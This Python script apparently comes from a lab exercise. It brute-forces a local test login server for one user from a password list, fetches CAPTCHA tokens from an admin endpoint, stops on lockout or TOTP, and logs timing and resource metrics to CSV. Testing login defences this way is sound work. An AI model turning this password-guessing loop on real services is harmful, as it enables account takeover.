import requests
import time
import csv
import os
import psutil

SERVER_URL = "http://127.0.0.1:5000/login"

TARGET_USER = "Tom"
PASSWORD_LIST = "passwordList.txt"
BRUTE_FORCE_RESULT = "bruteforce_results.csv"
CAPTCHA_URL = "http://127.0.0.1:5000/admin/get_captcha_token"
GROUP_SEED = "29527996"


def get_captcha_token(username):
    try:
        r = requests.post(
            f"{CAPTCHA_URL}/{GROUP_SEED}",
            json={"username": username}
        )
        return r.json().get("captcha_token")
    except:
        return None


def try_password(password):
    try:
        start_req = time.time()
        response = requests.post(
            SERVER_URL,
            json={"username": TARGET_USER, "password": password}
        )
        latency = (time.time() - start_req) * 1000
        # Account locked
        if response.json().get("error") == "locked":
            return False, "locked", latency
        # CAPTCHA required
        if response.json().get("captcha_required"):
            token = get_captcha_token(TARGET_USER)
            latency = (time.time() - start_req) * 1000
            if not token:
                return False, "captcha_failed", latency

            response = requests.post(
                SERVER_URL,
                json={"username": TARGET_USER, "password": password, "token": token}
            )
            latency = (time.time() - start_req) * 1000

        if response.json().get("TOTP_required"):
            return False, "TOTP_required", latency

        try:
            status = response.json().get("status", "fail")
        except Exception as _:
            status = "fail"
    except Exception as _:
        return False, "error", 0

    return status == "ok", response.status_code, latency


def run_bruteforce():
    results = []
    start_time = time.time()
    total_attempts = 0
    total_latency = 0
    time_to_crack = None
    cracked = False
    process = psutil.Process(os.getpid())
    process.cpu_percent(None)

    with open(PASSWORD_LIST, "r", encoding="utf-8") as f:
        for pw in f:
            pw = pw.strip()
            if not pw:
                continue

            total_attempts += 1
            success, status, latency = try_password(pw)
            result = "success" if success else "fail"
            runtime = (time.time() - start_time) * 1000
            total_latency += latency
            results.append([pw, result, runtime, status, latency])
            if status == "locked" or status == "TOTP_required":
                break

            if success:
                cracked = True
                time_to_crack = runtime
                break

    total_time = time.time() - start_time
    attempts_per_second = total_attempts / total_time if total_time > 0 else 0
    success_rate = 1 if cracked else 0
    avg_latency = total_latency / total_attempts if total_attempts > 0 else 0
    cpu_usage = process.cpu_percent(None)
    memory_usage = process.memory_info().rss / (1024 * 1024)  # MB

    with open(BRUTE_FORCE_RESULT, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["password", "result", "runtime", "http_status", "latency_ms"])
        writer.writerows(results)
        writer.writerow([])
        writer.writerow(["total_attempts", total_attempts])
        writer.writerow(["total_time_ms", round(total_time * 1000, 2)])
        writer.writerow(["attempts_per_second", round(attempts_per_second, 2)])
        writer.writerow(["time_to_crack_ms", round(time_to_crack, 2) if cracked else "N/A"])
        writer.writerow(["success_rate", success_rate])
        writer.writerow(["average_latency_ms", round(avg_latency, 2)])
        writer.writerow(["cpu_usage_percent", cpu_usage])
        writer.writerow(["memory_usage_mb", round(memory_usage, 2)])


if __name__ == "__main__":
    run_bruteforce()
